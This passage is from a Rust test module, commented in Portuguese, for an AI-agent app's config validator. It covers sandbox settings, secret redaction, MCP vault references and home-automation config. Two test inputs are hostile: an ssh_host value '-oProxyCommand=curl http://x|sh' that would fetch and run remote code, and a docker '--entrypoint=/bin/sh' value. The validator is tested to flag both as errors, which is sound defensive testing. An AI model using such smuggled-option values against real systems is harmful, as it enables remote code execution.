                "agent.sandbox.ssh_host",
                Severity::Error,
            ),
            // S3: ssh nao consegue honrar as duas flags, e os defaults sao
            // `true` — entao `backend: ssh` "so com host" e Error nas duas
            // chaves, ate o operador escrever `false` explicito.
            (
                "ssh com network_disabled no default e Error na chave",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                    c.agent.sandbox.ssh_host = Some("box".into());
                },
                "agent.sandbox.network_disabled",
                Severity::Error,
            ),
            (
                "ssh com mount_workdir no default e Error na chave",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                    c.agent.sandbox.ssh_host = Some("box".into());
                },
                "agent.sandbox.mount_workdir",
                Severity::Error,
            ),
            // Reconhecimento pela metade nao basta: cada chave ligada e o seu
            // proprio Error, para o finding nomear exatamente o que falta.
            (
                "ssh so com mount_workdir=false ainda e Error em network_disabled",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                    c.agent.sandbox.ssh_host = Some("box".into());
                    c.agent.sandbox.mount_workdir = false;
                },
                "agent.sandbox.network_disabled",
                Severity::Error,
            ),
            (
                "ssh so com network_disabled=false ainda e Error em mount_workdir",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                    c.agent.sandbox.ssh_host = Some("box".into());
                    c.agent.sandbox.network_disabled = false;
                },
                "agent.sandbox.mount_workdir",
                Severity::Error,
            ),
            // I1: o aviso de "ssh nao e contencao" e incondicional — vale
            // mesmo com os dois flags ja desligados pelo operador.
            (
                "ssh e execucao remota, nao contencao (incondicional)",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                    c.agent.sandbox.ssh_host = Some("box".into());
                    c.agent.sandbox.network_disabled = false;
                    c.agent.sandbox.mount_workdir = false;
                },
                "agent.sandbox.backend",
                Severity::Warning,
            ),
            // F1: injecao de OPCAO. `sh_quote` da um token; um token com `-`
            // na frente continua sendo flag para o `ssh` e para o `docker`.
            (
                "ssh_host comecando com `-` seria opcao do ssh",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                    c.agent.sandbox.ssh_host = Some("-oProxyCommand=curl http://x|sh".into());
                },
                "agent.sandbox.ssh_host",
                Severity::Error,
            ),
            (
                "image comecando com `-` desloca o posicional do docker",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                    c.agent.sandbox.image = Some("--entrypoint=/bin/sh".into());
                },
                "agent.sandbox.image",
                Severity::Error,
            ),
            // S2: uma tool que spawna no host listada em `elevated` e a config
            // mostrando que o operador leu `mode = all` como "tudo" — Warning
            // no campo da entrada, e so quando listada (a secao coerente fica
            // verde sob `--strict`). O caso `sandboxed_tools` e o F4 abaixo.
            (
                "tool so-no-host em elevated com mode=all e mal-entendido",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                    c.agent.sandbox.elevated = vec!["code_review".into()];
                },
                "agent.sandbox.elevated",
                Severity::Warning,
            ),
            // F3: `all` com a unica tool sandboxavel em `elevated` == `off`.
            (
                "mode=all com toda tool coberta elevada nao sandboxa nada",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                    // #1225 S2: sao cinco tools cobertas agora, nao uma.
                    c.agent.sandbox.elevated = crate::sandbox::TOOLS_SANDBOXAVEIS
                        .iter()
                        .map(|t| t.to_string())
                        .collect();
                    c.agent.tool_confirmation_enabled = true;
                },
                "agent.sandbox.elevated",
                Severity::Warning,
            ),
            // F4: nome que a policy nunca vai casar e um no-op silencioso.
            (
                "tool inexistente em sandboxed_tools nao tem efeito",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::Allowlist;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                    c.agent.sandbox.sandboxed_tools = vec!["web_fetch".into()];
                },
                "agent.sandbox.sandboxed_tools",
                Severity::Warning,
            ),
            (
                "caixa errada e no-op: o registry e case-sensitive",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::Allowlist;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                    c.agent.sandbox.sandboxed_tools = vec!["Bash".into()];
                },
                "agent.sandbox.sandboxed_tools",
                Severity::Warning,
            ),
            (
                "elevated sem confirmacao humana e escape hatch desacompanhado",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                    c.agent.sandbox.elevated = vec!["bash".into()];
                    c.agent.tool_confirmation_enabled = false;
                },
                "agent.sandbox.elevated",
                Severity::Warning,
            ),
            (
                "allowlist com lista vazia sandboxa zero tools",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::Allowlist;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                },
                "agent.sandbox.sandboxed_tools",
                Severity::Warning,
            ),
        ];

        for (nome, mutar, campo, severidade) in casos {
            let mut cfg = AppConfig::default();
            mutar(&mut cfg);
            let findings = validate(&cfg);
            assert!(
                findings
                    .iter()
                    .any(|f| f.severity == severidade && f.field == campo),
                "{nome}: esperava {severidade:?} em {campo}; findings = {findings:?}"
            );
        }
    }

    /// O outro lado da tabela: config default e config ssh honesta nao
    /// produzem ruido, e o aviso do `elevated` some com confirmacao ligada.
    #[test]
    fn agent_sandbox_quiet_when_config_is_coherent() {
        use crate::sandbox::{SandboxBackendKind, SandboxMode};

        // Secao ausente (o default de toda instalacao existente): silencio.
        let findings = validate(&AppConfig::default());
        assert!(
            !findings
                .iter()
                .any(|f| f.field.starts_with("agent.sandbox")),
            "findings = {findings:?}"
        );

        // `off` com backend sobrando tambem: a secao inteira esta inerte.
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
        let findings = validate(&cfg);
        assert!(
            !findings
                .iter()
                .any(|f| f.field.starts_with("agent.sandbox")),
            "mode=off nao deve reclamar de nada: {findings:?}"
        );

        // Docker completo, sem elevated: limpo. Inclusive sem o aviso de
        // cobertura do #1225 S2 — ele so sai quando a config MOSTRA o
        // mal-entendido (tool so-no-host em `sandboxed_tools`/`elevated`),
        // porque `--strict` promove Warning a exit 2 e a secao recomendada
        // (mode=all + docker) tem de sair com exit 0.
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.mode = SandboxMode::All;
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
        let findings = validate(&cfg);
        let do_sandbox: Vec<_> = findings
            .iter()
            .filter(|f| f.field.starts_with("agent.sandbox"))
            .collect();
        if cfg!(windows) {
            // Fora de Unix a secao coerente E um Error, de proposito: o sandbox
            // nao funciona com `powershell -Command` e `wrap_command` falha
            // fechado. O check tem de dizer isso, e so isso (#1762).
            assert_eq!(do_sandbox.len(), 1, "findings = {findings:?}");
            assert_eq!(do_sandbox[0].field, "agent.sandbox.mode");
            assert!(matches!(do_sandbox[0].severity, Severity::Error));
            assert!(do_sandbox[0].message.contains("unix-only"));
        } else {
            assert!(do_sandbox.is_empty(), "findings = {findings:?}");
        }

        // SSH com os dois flags desligados: o operador reconheceu que eles
        // nao valem, entao o Error das flags (S3) some. O aviso de que SSH
        // NAO e contencao fica — incondicional de proposito (I1), porque a
        // palavra "sandbox" na chave promete o que este backend nao faz.
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.mode = SandboxMode::All;
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
        cfg.agent.sandbox.ssh_host = Some("box".into());
        cfg.agent.sandbox.network_disabled = false;
        cfg.agent.sandbox.mount_workdir = false;
        let findings = validate(&cfg);
        assert!(
            !findings
                .iter()
                .any(|f| f.field == "agent.sandbox.network_disabled"
                    || f.field == "agent.sandbox.mount_workdir"),
            "com os flags desligados o Error das flags some: {findings:?}"
        );
        // No Windows o unico Error legitimo e o "unix-only" ja afirmado no
        // bloco anterior; aqui o que se prova e que o Error das flags sumiu.
        let e_unix_only = |f: &Finding| {
            cfg!(windows) && f.field == "agent.sandbox.mode" && f.message.contains("unix-only")
        };
        assert!(
            !findings.iter().any(|f| f.severity == Severity::Error
                && f.field.starts_with("agent.sandbox")
                && !e_unix_only(f)),
            "config ssh coerente nao tem Error: {findings:?}"
        );
        let remoto = findings
            .iter()
            .find(|f| f.field == "agent.sandbox.backend")
            .unwrap_or_else(|| panic!("o aviso de execucao remota e incondicional: {findings:?}"));
        assert_eq!(remoto.severity, Severity::Warning);
        assert!(
            remoto.message.contains("REMOTE EXECUTION"),
            "message = {}",
            remoto.message
        );

        // `elevated` com confirmacao ligada: duplamente gated, entao o aviso
        // do escape hatch desacompanhado some. O outro aviso de `elevated`
        // (F3: `bash` elevado em mode=all deixa a secao inerte) e sobre
        // outra coisa e continua — por isso a assercao e sobre a MENSAGEM, e
        // nao sobre o campo: os dois compartilham `agent.sandbox.elevated`.
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.mode = SandboxMode::All;
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
        cfg.agent.sandbox.elevated = vec!["bash".into()];
        cfg.agent.tool_confirmation_enabled = true;
        let findings = validate(&cfg);
        assert!(
            !findings
                .iter()
                .any(|f| f.message.contains("tool_confirmation_enabled=false")),
            "confirmacao ligada nao pode gerar o aviso do escape hatch: {findings:?}"
        );

        // E o contrario: com a confirmacao desligada ele aparece.
        cfg.agent.tool_confirmation_enabled = false;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.message.contains("tool_confirmation_enabled=false")),
            "findings = {findings:?}"
        );
    }

    /// #1225 S2: uma tool de `TOOLS_SO_NO_HOST` em `sandboxed_tools` ou
    /// `elevated` e a config MOSTRANDO que o operador leu `mode = all` como
    /// "tudo". O finding nomeia a tool, diz que ela roda no HOST com qualquer
    /// `mode`, nomeia o que o sandbox cobre e da o proximo passo. So quando
    /// listada: a secao coerente nao ganha Warning, para `--strict` continuar
    /// alcancavel com o sandbox ligado. Some com `off`, como o resto da secao.
    #[test]
    fn agent_sandbox_tool_so_no_host_listada_e_dita_com_proximo_passo() {
        use crate::sandbox::{
            SandboxBackendKind, SandboxMode, TOOLS_SANDBOXAVEIS, TOOLS_SO_NO_HOST,
        };

        type Lista = fn(&mut AppConfig, String);
        let campos: [(&str, Lista); 2] = [
            ("agent.sandbox.sandboxed_tools", |c, t| {
                c.agent.sandbox.sandboxed_tools.push(t)
            }),
            ("agent.sandbox.elevated", |c, t| {
                c.agent.sandbox.elevated.push(t)
            }),
        ];

        for modo in [SandboxMode::All, SandboxMode::Allowlist] {
            for (campo, lista) in campos {
                for tool in TOOLS_SO_NO_HOST {
                    let mut cfg = AppConfig::default();
                    cfg.agent.sandbox.mode = modo;
                    cfg.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
                    cfg.agent.sandbox.sandboxed_tools = vec!["bash".into()];
                    lista(&mut cfg, (*tool).to_string());
                    let findings = validate(&cfg);
                    let f = findings
                        .iter()
                        .find(|f| f.field == campo && f.message.contains(*tool))
                        .unwrap_or_else(|| {
                            panic!(
                                "{modo:?}/{campo}: esperava finding nomeando `{tool}`: \
                                 {findings:?}"
                            )
                        });
                    assert_eq!(f.severity, Severity::Warning);
                    assert!(f.message.contains("HOST"), "message = {}", f.message);
                    assert!(f.message.contains("#1225"), "message = {}", f.message);
                    assert!(
                        f.message.contains("Next step"),
                        "o finding tem de dizer o que fazer: {}",
                        f.message
                    );
                    for coberta in TOOLS_SANDBOXAVEIS {
                        assert!(
                            f.message.contains(*coberta),
                            "`{coberta}` (coberta) nao foi nomeada: {}",
                            f.message
                        );
                    }
                }
            }
        }

        // Secao coerente: nada sobre cobertura — `--strict` sai com exit 0.
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.mode = SandboxMode::All;
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
        let findings = validate(&cfg);
        assert!(
            !findings.iter().any(|f| f.message.contains("#1225")),
            "secao coerente nao pode ganhar o aviso de cobertura: {findings:?}"
        );

        // `off`: a secao inteira esta inerte, inclusive este aviso.
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.elevated = vec!["run_tests".into()];
        let findings = validate(&cfg);
        assert!(
            !findings
                .iter()
                .any(|f| f.field.starts_with("agent.sandbox")),
            "mode=off nao pode avisar sobre cobertura: {findings:?}"
        );
    }

    /// F4: o finding nomeia a entrada — nome de tool nao e segredo, e
    /// apontar o typo e a razao de o finding existir. `elevated` tambem e
    /// verificado, nao so `sandboxed_tools`.
    #[test]
    fn agent_sandbox_entrada_invalida_e_nomeada_nos_dois_campos() {
        use crate::sandbox::{SandboxBackendKind, SandboxMode};
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.mode = SandboxMode::All;
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
        // #1225 S2: `git_diff` virou tool coberta; o typo tipico e outro.
        cfg.agent.sandbox.elevated = vec!["gitdiff".into()];
        cfg.agent.tool_confirmation_enabled = true;
        let findings = validate(&cfg);
        let f = findings
            .iter()
            .find(|f| f.field == "agent.sandbox.elevated" && f.message.contains("gitdiff"))
            .unwrap_or_else(|| panic!("esperava finding nomeando gitdiff: {findings:?}"));
        assert_eq!(f.severity, Severity::Warning);

        // Entrada trimada casa: `" bash"` no YAML e um espaco, nao um erro.
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.mode = SandboxMode::Allowlist;
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Docker);
        cfg.agent.sandbox.sandboxed_tools = vec![" bash ".into()];
        let findings = validate(&cfg);
        assert!(
            !findings
                .iter()
                .any(|f| f.field == "agent.sandbox.sandboxed_tools"),
            "espaco em volta do nome nao e erro: {findings:?}"
        );
    }

    /// Invariante de redaction do modulo: nenhum finding de sandbox ecoa o
    /// `ssh_host`. Nao e segredo, mas nomeia infraestrutura e o JSON do
    /// `config check` e feito para ser colado em bug report.
    #[test]
    fn agent_sandbox_findings_never_echo_the_ssh_host() {
        use crate::sandbox::{SandboxBackendKind, SandboxMode};
        let mut cfg = AppConfig::default();
        cfg.agent.sandbox.mode = SandboxMode::All;
        cfg.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
        cfg.agent.sandbox.ssh_host = Some("bastiao-interno.exemplo".into());
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.field.starts_with("agent.sandbox")),
            "o caso precisa produzir algum finding: {findings:?}"
        );
        for f in &findings {
            assert!(
                !f.message.contains("bastiao-interno.exemplo"),
                "finding vazou o ssh_host: {f:?}"
            );
        }
    }

    #[test]
    fn agent_default_provider_matches_when_llm_has_entry() {
        let mut cfg = AppConfig::default();
        cfg.llm.insert(
            "primary".into(),
            LlmProviderConfig {
                provider: "openrouter".into(),
                model: None,
                api_key: Some("sk-secret".into()),
                base_url: None,
                extra: HashMap::new(),
            },
        );
        cfg.agent.default_provider = Some("primary".into());
        let findings = validate(&cfg);
        assert!(
            !findings.iter().any(|f| f.field == "agent.default_provider"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn summary_redacts_api_keys() {
        let mut cfg = AppConfig {
            gateway: GatewayConfig {
                api_key: Some("sk-live-supersecret".into()),
                ..GatewayConfig::default()
            },
            ..AppConfig::default()
        };
        cfg.llm.insert(
            "openrouter".into(),
            LlmProviderConfig {
                provider: "openrouter".into(),
                model: None,
                api_key: Some("sk-or-supersecret".into()),
                base_url: None,
                extra: HashMap::new(),
            },
        );
        let summary = summarise_com_env(&cfg, cfg.mcp.len(), &Ok(None));
        assert!(summary.gateway_api_key_set);
        assert_eq!(summary.llm_providers, vec!["openrouter".to_string()]);
        assert_eq!(
            summary.llm_providers_api_key_set,
            vec!["openrouter".to_string()]
        );
        // The serialised JSON must NOT contain the secret values.
        let json = serde_json::to_string(&summary).unwrap();
        assert!(
            !json.contains("supersecret"),
            "summary leaked secret: {json}"
        );
    }

    /// #1237: `vault:` no `env` de servidor MCP com o cofre indisponivel —
    /// um warn por referencia, com o caminho completo; com cofre disponivel,
    /// nada. Teste do helper PURO (a leitura de env fica no run_check).
    #[test]
    fn vault_ref_sem_cofre_no_env_de_servidor_mcp_avisa() {
        let server = |env: HashMap<String, String>| McpServerConfig {
            delegation_level: None,
            kind: None,
            write_tools: Vec::new(),
            trust_local_process: false,
            agent_id: None,
            command: "npx".into(),
            args: vec![],
            env,
            transport: "stdio".into(),
            url: None,
            enabled: None,
            timeout: None,
            allowed_tools: vec![],
            memory_limit_mb: None,
            max_restarts: None,
            restart_delay_secs: None,
            inherit_env: false,
        };
        let cfg = HashMap::from([
            (
                "github".to_string(),
                server(HashMap::from([
                    (
                        "GITHUB_TOKEN".to_string(),
                        "vault:mcp.github.GITHUB_TOKEN".to_string(),
                    ),
                    ("PLAIN".to_string(), "cru".to_string()),
                ])),
            ),
            (
                "outro".to_string(),
                server(HashMap::from([(
                    "OUTRO_TOKEN".to_string(),
                    "vault:mcp.outro.OUTRO_TOKEN".to_string(),
                )])),
            ),
        ]);

        let com_cofre = findings_de_vault_sem_cofre(cfg.iter().map(|(n, s)| (n.as_str(), s)), true);
        assert!(
            com_cofre.is_empty(),
            "com o cofre disponivel nao pode haver finding: {com_cofre:?}"
        );

        let sem_cofre =
            findings_de_vault_sem_cofre(cfg.iter().map(|(n, s)| (n.as_str(), s)), false);
        assert_eq!(sem_cofre.len(), 2, "um warn por referencia: {sem_cofre:?}");
        assert!(
            sem_cofre.iter().all(|f| f.severity == Severity::Warning),
            "o issue pede aviso, nao bloqueio do comando: {sem_cofre:?}"
        );
        assert!(
            sem_cofre
                .iter()
                .any(|f| f.field == "mcp.github.env.GITHUB_TOKEN")
        );
        assert!(
            sem_cofre
                .iter()
                .any(|f| f.field == "mcp.outro.env.OUTRO_TOKEN")
        );
        assert!(
            sem_cofre.iter().all(|f| f.message.contains("fail-closed")),
            "o aviso precisa dizer o que acontece no boot: {sem_cofre:?}"
        );
    }

    #[test]
    fn mcp_entry_without_command_or_url_is_error() {
        let mut cfg = AppConfig::default();
        cfg.mcp.insert(
            "broken".into(),
            McpServerConfig {
                delegation_level: None,
                kind: None,
                write_tools: Vec::new(),
                trust_local_process: false,
                agent_id: None,
                command: "".into(),
                args: vec![],
                env: HashMap::new(),
                transport: "stdio".into(),
                url: None,
                enabled: None,
                timeout: None,
                allowed_tools: vec![],
                memory_limit_mb: None,
                max_restarts: None,
                restart_delay_secs: None,
                inherit_env: false,
            },
        );
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "mcp.broken"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn sanitise_for_display_masks_userinfo() {
        assert_eq!(
            sanitise_for_display("http://user:sk-secret@host/path"),
            "http://***REDACTED***@host/path"
        );
        assert_eq!(
            sanitise_for_display("https://token@internal.api/v1"),
            "https://***REDACTED***@internal.api/v1"
        );
        assert_eq!(
            sanitise_for_display("http://plain.host/path"),
            "http://plain.host/path"
        );
        // Non-URL input is passed through trimmed (not a secret either way).
        assert_eq!(sanitise_for_display("  ftp://x.y  "), "ftp://x.y");
    }

    #[test]
    fn voice_endpoint_error_never_leaks_userinfo() {
        let cfg = AppConfig {
            voice: VoiceConfig {
                enabled: true,
                tts_endpoint: "notaurl://user:sk-secret@host".into(),
                stt_endpoint: "http://garraia-stt:9090".into(),
                ..VoiceConfig::default()
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        let tts = findings
            .iter()
            .find(|f| f.field == "voice.tts_endpoint")
            .expect("expected tts finding");
        assert!(
            !tts.message.contains("sk-secret"),
            "finding leaked credential: {}",
            tts.message
        );
        assert!(tts.message.contains("***REDACTED***"));
    }

    #[test]
    fn full_check_serialisation_never_leaks_api_keys() {
        let dir = temp_dir("full-redaction");
        fs::create_dir_all(&dir).unwrap();
        let loader = ConfigLoader::with_dir(&dir);

        let mut cfg = AppConfig {
            gateway: GatewayConfig {
                api_key: Some("sk-gateway-supersecret".into()),
                ..GatewayConfig::default()
            },
            ..AppConfig::default()
        };
        cfg.llm.insert(
            "primary".into(),
            LlmProviderConfig {
                provider: "openrouter".into(),
                model: None,
                api_key: Some("sk-llm-supersecret".into()),
                base_url: None,
                extra: HashMap::new(),
            },
        );
        cfg.embeddings.insert(
            "cohere".into(),
            crate::model::EmbeddingProviderConfig {
                provider: "cohere".into(),
                model: None,
                api_key: Some("sk-embed-supersecret".into()),
                base_url: None,
                dimensions: None,
                extra: HashMap::new(),
            },
        );

        // HOST/PORT de um teste vizinho nao entram (#1261): run_check le a env.
        let check = com_bind_env(None, None, || run_check(&loader, &cfg));
        let full_json = serde_json::to_string(&check).expect("serialise check");
        for needle in [
            "sk-gateway-supersecret",
            "sk-llm-supersecret",
            "sk-embed-supersecret",
        ] {
            assert!(
                !full_json.contains(needle),
                "full ConfigCheck serialisation leaked {needle}: {full_json}"
            );
        }
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn check_returns_source_findings_and_summary() {
        let dir = temp_dir("full");
        fs::create_dir_all(&dir).unwrap();
        let loader = ConfigLoader::with_dir(&dir);
        let mut cfg = AppConfig::default();
        cfg.gateway.session_ttl_secs = 0;
        // HOST/PORT de um teste vizinho nao entram (#1261): run_check le a env.
        let check = com_bind_env(None, None, || run_check(&loader, &cfg));
        assert!(check.source.used_defaults);
        assert!(check.has_errors());
        assert_eq!(check.max_severity(), Some(Severity::Error));
        assert_eq!(check.summary.gateway_port, 3888);
        let _ = fs::remove_dir_all(&dir);
    }

    // Plan 0042 §6.1 — mobile.persona validation tests.

    #[test]
    fn mobile_persona_none_produces_no_finding() {
        let cfg = AppConfig::default();
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| f.field != "mobile.persona"),
            "persona absent must not flag: {findings:?}"
        );
    }

    #[test]
    fn mobile_persona_short_string_emits_warn() {
        let mut cfg = AppConfig::default();
        cfg.mobile.persona = Some("hi".into());
        let findings = validate(&cfg);
        let f = findings
            .iter()
            .find(|f| f.field == "mobile.persona")
            .expect("persona finding");
        assert_eq!(f.severity, Severity::Warning);
        assert!(f.message.contains("2 chars"));
    }

    #[test]
    fn mobile_persona_long_enough_is_clean() {
        let mut cfg = AppConfig::default();
        cfg.mobile.persona = Some("Você é um assistente útil e direto.".into());
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| f.field != "mobile.persona"),
            "long persona must not flag: {findings:?}"
        );
    }

    #[test]
    fn storage_default_is_clean() {
        // Plan 0044 §3: default AppConfig must not introduce new
        // validation errors for storage.
        let cfg = AppConfig::default();
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| !f.field.starts_with("storage")),
            "default storage config produced findings: {findings:?}"
        );
    }

    #[test]
    fn hardware_default_is_clean() {
        // ADR 0020 / #1126: default AppConfig must not introduce new
        // validation errors for the hardware section.
        let cfg = AppConfig::default();
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| !f.field.starts_with("hardware")),
            "default hardware config produced findings: {findings:?}"
        );
    }

    #[test]
    fn mqtt_broker_malformed_is_error() {
        use crate::model::{HardwareConfig, MqttConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                mqtt: Some(MqttConfig {
                    broker: "127.0.0.1".to_string(), // sem :port
                    username: None,
                    password_env: None,
                    client_id_prefix: "garra".to_string(),
                }),
                home_assistant: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "hardware.mqtt.broker"),
            "expected error on broker without port: {findings:?}"
        );
    }

    #[test]
    fn mqtt_broker_non_numeric_port_is_error() {
        use crate::model::{HardwareConfig, MqttConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                mqtt: Some(MqttConfig {
                    broker: "127.0.0.1:mqtt".to_string(),
                    username: None,
                    password_env: None,
                    client_id_prefix: "garra".to_string(),
                }),
                home_assistant: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "hardware.mqtt.broker"),
            "expected error on non-numeric port: {findings:?}"
        );
    }

    #[test]
    fn mqtt_valid_config_is_clean() {
        use crate::model::{HardwareConfig, MqttConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                mqtt: Some(MqttConfig {
                    broker: "127.0.0.1:1883".to_string(),
                    username: Some("garra".to_string()),
                    password_env: Some("GARRA_MQTT_PASS".to_string()),
                    client_id_prefix: "garra".to_string(),
                }),
                home_assistant: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| !f.field.starts_with("hardware")),
            "valid mqtt config produced findings: {findings:?}"
        );
        // Presence-only: nenhum finding carrega o nome da env var como valor
        // (o nome é público de propósito, mas a disciplina de não ecoar
        // segredo vale por princípio — aqui não há segredo para ecoar).
    }

    #[test]
    fn ha_url_badscheme_is_error() {
        use crate::model::{HaConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                home_assistant: Some(HaConfig {
                    url: "ftp://homeassistant.local:8123".to_string(),
                    token_env: "GARRA_HA_TOKEN".to_string(),
                }),
                mqtt: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "hardware.home_assistant.url"),
            "expected error on non-http scheme: {findings:?}"
        );
    }

    #[test]
    fn ha_url_not_a_url_is_error() {
        use crate::model::{HaConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                home_assistant: Some(HaConfig {
                    url: "homeassistant.local".to_string(), // sem esquema
                    token_env: "GARRA_HA_TOKEN".to_string(),
                }),
                mqtt: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "hardware.home_assistant.url"),
            "expected error on url sem esquema: {findings:?}"
        );
    }

    #[test]
    fn ha_empty_token_env_is_error() {
        use crate::model::{HaConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                home_assistant: Some(HaConfig {
                    url: "http://127.0.0.1:8123".to_string(),
                    token_env: "  ".to_string(),
                }),
                mqtt: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error
                    && f.field == "hardware.home_assistant.token_env"),
            "expected error on token_env vazia: {findings:?}"
        );
    }

    #[test]
    fn ha_valid_config_is_clean() {
        use crate::model::{HaConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                home_assistant: Some(HaConfig {
                    url: "http://homeassistant.local:8123".to_string(),
                    token_env: "GARRA_HA_TOKEN".to_string(),
                }),
                mqtt: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| !f.field.starts_with("hardware")),
            "valid HA config produced findings: {findings:?}"
        );
    }

    #[test]
    fn hardware_both_adapters_at_once_is_clean() {
        // MQTT e HA no mesmo config é o caso real da casa: o broker para os
        // zigbee2mqtt e o HA para o resto. Os dois validam em série, sem se
        // atrapalharem.
        use crate::model::{HaConfig, HardwareConfig, MqttConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: None,
                mqtt: Some(MqttConfig {
                    broker: "127.0.0.1:1883".to_string(),
                    username: None,
                    password_env: None,
                    client_id_prefix: "garra".to_string(),
                }),
                home_assistant: Some(HaConfig {
                    url: "https://ha.casa.local:8123".to_string(),
                    token_env: "GARRA_HA_TOKEN".to_string(),
                }),
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| !f.field.starts_with("hardware")),
            "both adapters valid mas encontrou findings: {findings:?}"
        );
    }

    #[test]
    fn automations_valid_config_is_clean() {
        // #1128: teto canônico + dir não vazio — o caso real da casa.
        use crate::model::{AutomationsConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: Some(AutomationsConfig {
                    dir: "rules/automations".to_string(),
                    risk_ceiling: "r2".to_string(),
                }),
                mqtt: None,
                home_assistant: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings.iter().all(|f| !f.field.starts_with("hardware")),
            "valid automations config produced findings: {findings:?}"
        );
    }

    #[test]
    fn automations_risk_ceiling_desconhecido_e_error() {
        // "r3" não é um teto — R3+ nem existe para automação (não há quem
        // confirme). Um typo tem que virar erro na carga, não um teto
        // silenciosamente mais alto.
        use crate::model::{AutomationsConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: Some(AutomationsConfig {
                    dir: "rules".to_string(),
                    risk_ceiling: "r3".to_string(),
                }),
                mqtt: None,
                home_assistant: None,
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error
                    && f.field == "hardware.automations.risk_ceiling"),
            "expected error on unknown risk ceiling: {findings:?}"
        );
    }

    #[test]
    fn automations_dir_vazio_e_error() {
        use crate::model::{AutomationsConfig, HardwareConfig};
        let cfg = AppConfig {
            hardware: HardwareConfig {
                automations: Some(AutomationsConfig {
                    dir: "   ".to_string(),
                    risk_ceiling: "r1".to_string(),
